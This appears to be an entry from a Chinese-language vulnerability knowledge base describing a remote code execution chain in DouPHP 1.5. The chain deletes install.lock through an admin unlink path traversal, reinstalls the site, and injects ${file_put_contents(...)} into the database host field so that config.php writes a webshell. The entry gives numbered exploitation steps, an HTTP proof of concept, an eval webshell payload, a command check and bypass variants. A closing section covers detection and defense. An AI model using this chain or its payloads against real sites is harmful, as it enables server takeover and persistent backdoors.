---
id: web-php-rce-douphp-config-reinstall-file-put-contents
title: DouPHP 1.5 删 install.lock 重装 + 数据库主机字段注入 ${file_put_contents(...)}：config.php 双引号二次解析写 WebShell
type: scenario
domain: web
path: web/php/rce
technique: douphp-config-double-quote-reparse-rce
tags:
- php
- douphp
- cms
- code-execution
- variable-interpolation
- install-lock
- webshell
cve: []
severity: high
confidence: high
affected_versions: DouPHP v1.5 Release 20190711
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T07:08:12+08:00'
  notes: 已对照原文与截图核对：img21 config.php 用双引号保存 $dbhost/$dbname/$dbpass；img22 unlink(ROOT_PATH.M_PATH.'/theme/'.$_CFG['mobile_theme'].'/images/'.$mobile_logo)；img24/25 mobile_logo 取自 config 表且 UPDATE value 可控；img26 value=../../data/install.lock；img27 删除成功；img28 重装；img29 数据库账号字段 ${file_put_contents($_REQU...；img30/31 实际 URL 为 /data/config.php?6=ast.php&66=... 与 /data/ast.php。已据此修正卡内路径：config.php/ast.php 均在 data/ 目录（原卡误写站点根 /config.php、/ast.php），staging 与 knowledge 卡同步修改。affected_versions 按原文 v1.5 Release 20190711 设置。判重：与 install-config-unescaped-dbname 为不同缺陷（双引号二次解析+删锁重装），dedup 全 related/new，dup-scan 无本卡 pair。未复现。
url: /docs/web/php/rce/web-php-rce-douphp-config-reinstall-file-put-contents/
draft: false
kb_aliases:
- DouPHP 代码执行
- install.lock 删除重装
- config.php 双引号二次解析
- ${file_put_contents} 写马
- mobile_logo unlink 删除
- DouPHP RCE
---

## 一句话结论

DouPHP 1.5 的 `config.php` 用双引号字符串保存数据库配置，攻击者可先借后台图片上传处的 `unlink()` 配合配置表 `mobile_logo` 值删除 `data/install.lock`，重新进入安装流程；在"数据库主机"字段填入 `${file_put_contents($_REQUEST[6], $_REQUEST[66])}`，安装程序把它原样写进 `config.php` 的双引号字符串，之后访问 `data/config.php?6=shell.php&66=<木马内容>` 时 PHP 对双引号内的 `${...}` 做二次解析并执行函数调用，从而写出 WebShell。

## 原理

- **写入点（config.php）**：DouPHP 安装程序把表单里的数据库主机/账号/密码等直接写进 `config.php` 的 `$dbhost = "..."` 等双引号赋值；PHP 对双引号字符串中的 `${...}` 会做变量/表达式解析（旧版本可执行函数调用，属于典型的"双引号二次解析"）。
- **前置（删除 install.lock）**：后台某图片上传/设置功能对 `$mobile_logo` 执行 `@unlink(ROOT_PATH . M_PATH . '/theme/' . $_CFG['mobile_theme'] . '/images/' . $mobile_logo)`；`$mobile_logo` 来自数据库 `config` 表（`SELECT value FROM config WHERE name='mobile_logo'`），而同一功能的 `UPDATE config SET value='$value' WHERE name='$name'` 允许 POST 修改任意配置值。
- **利用链**：把 `mobile_logo` 更新为 `../../data/install.lock` → 触发 unlink 删除安装锁 → 访问安装程序重装 → 数据库主机字段填 `${file_put_contents($_REQUEST[6], $_REQUEST[66])}` → 安装完成后 `config.php` 含有该表达式 → 访问 `data/config.php?6=ast.php&66=<?php @eval($_REQUEST[6])?>`，双引号二次解析在 `data/` 目录写出 `ast.php` WebShell。
- **为什么用 `${...}` 而不是直接双引号拼接**：单/双引号在配置值中会被转义，`${...}` 结构不依赖引号闭合，且解析发生在 config.php 被 include 时，能较隐蔽地执行函数。
- **为什么可行**：安装程序未对配置值做 PHP 代码字符过滤，config.php 使用双引号模板；安装锁可被后台 unlink 任意路径删除，重装流程又可被匿名/后台重新触发。

## 触发条件

- 目标为 DouPHP v1.5 Release 20190711（原文标注）。
- 拥有后台会话（用于访问图片上传/配置更新与触发 unlink），或找到等价的任意文件删除入口。
- `data/install.lock` 存在且可被 Web 进程删除；`data/` 目录可写（安装程序需要写 `data/config.php`）。
- PHP 版本仍支持双引号内 `${...}` 的表达式解析（PHP 8.2 起弃用/移除该行为）。

## 利用步骤

1. 登录 DouPHP 后台，进入图片/Logo 上传设置功能，抓上传/保存请求。
2. 修改 POST 中的 `value` 参数为 `../../data/install.lock`（对应 `$mobile_logo`），`name` 保持 `mobile_logo`；提交后数据库配置被更新。
3. 触发该功能的 unlink（再次保存/删除 Logo），`install.lock` 被删除，页面提示"删除成功"。
4. 访问站点根 `/install/`（或安装入口）重新安装；在"数据库主机"字段填入 `${file_put_contents($_REQUEST[6], $_REQUEST[66])}`，其余按正常值填写，完成安装。
5. 安装程序写出新的 `data/config.php`，其中 `$dbhost` 值为该表达式。
6. 访问 `http://target/data/config.php?6=ast.php&66=<?php @eval($_REQUEST[6])?>`，config.php 被解析时执行 `file_put_contents('ast.php', '<?php @eval($_REQUEST[6])?>')`，落地在 `data/` 目录。
7. 访问 `http://target/data/ast.php?6=whoami` 验证 WebShell。

## PoC

```http
# 1) 改写 mobile_logo 配置（后台图片设置处抓包，字段名按目标版本）
POST /admin/... HTTP/1.1
name=mobile_logo&value=../../data/install.lock

# 2) 重装时数据库主机填：
${file_put_contents($_REQUEST[6], $_REQUEST[66])}

# 3) 触发写入
GET /data/config.php?6=ast.php&66=<?php @eval($_REQUEST[6])?>
```

原文实测：安装页数据库账号字段填入 `${file_put_contents($_REQU...`（截图），访问 `data/config.php?6=ast.php&66=<?php @eval($_REQUEST[6])?>` 后成功写出 `data/ast.php` 并访问执行。

## 变体与关联

- 任何"安装程序把用户输入写进 config 双引号字符串"的 PHP CMS 都可能有同类二次解析（重装接管类漏洞，库内有云网 OA/TestLink 重装卡）。
- 后台 unlink 删除 install.lock 的思路与库内"任意文件删除删除安装锁"卡一致；也可用其他任意删除/写文件入口替代。
- 若 `${...}` 被修复，可尝试 `{$var}`、闭合双引号注入 `";system(...);//` 等 config 注入变体。

## 检测与防御

- 检测：配置更新请求中 `value` 含 `../` 指向 `install.lock`；重装请求中数据库主机字段含 `${`、`file_put_contents`、`$_REQUEST` 等 PHP 代码特征；`data/` 目录出现 `config.php` 被异常访问且带可疑 GET 参数。
- 防御：安装完成后保留 `install.lock` 且安装程序校验锁文件；后台 unlink 目标路径白名单/禁止 `..`；配置文件值转义并禁止 `${}`/`{$}` 二次解析；升级到不受影响版本；`data/` 目录配置为不可写（`data/config.php` 只读）。
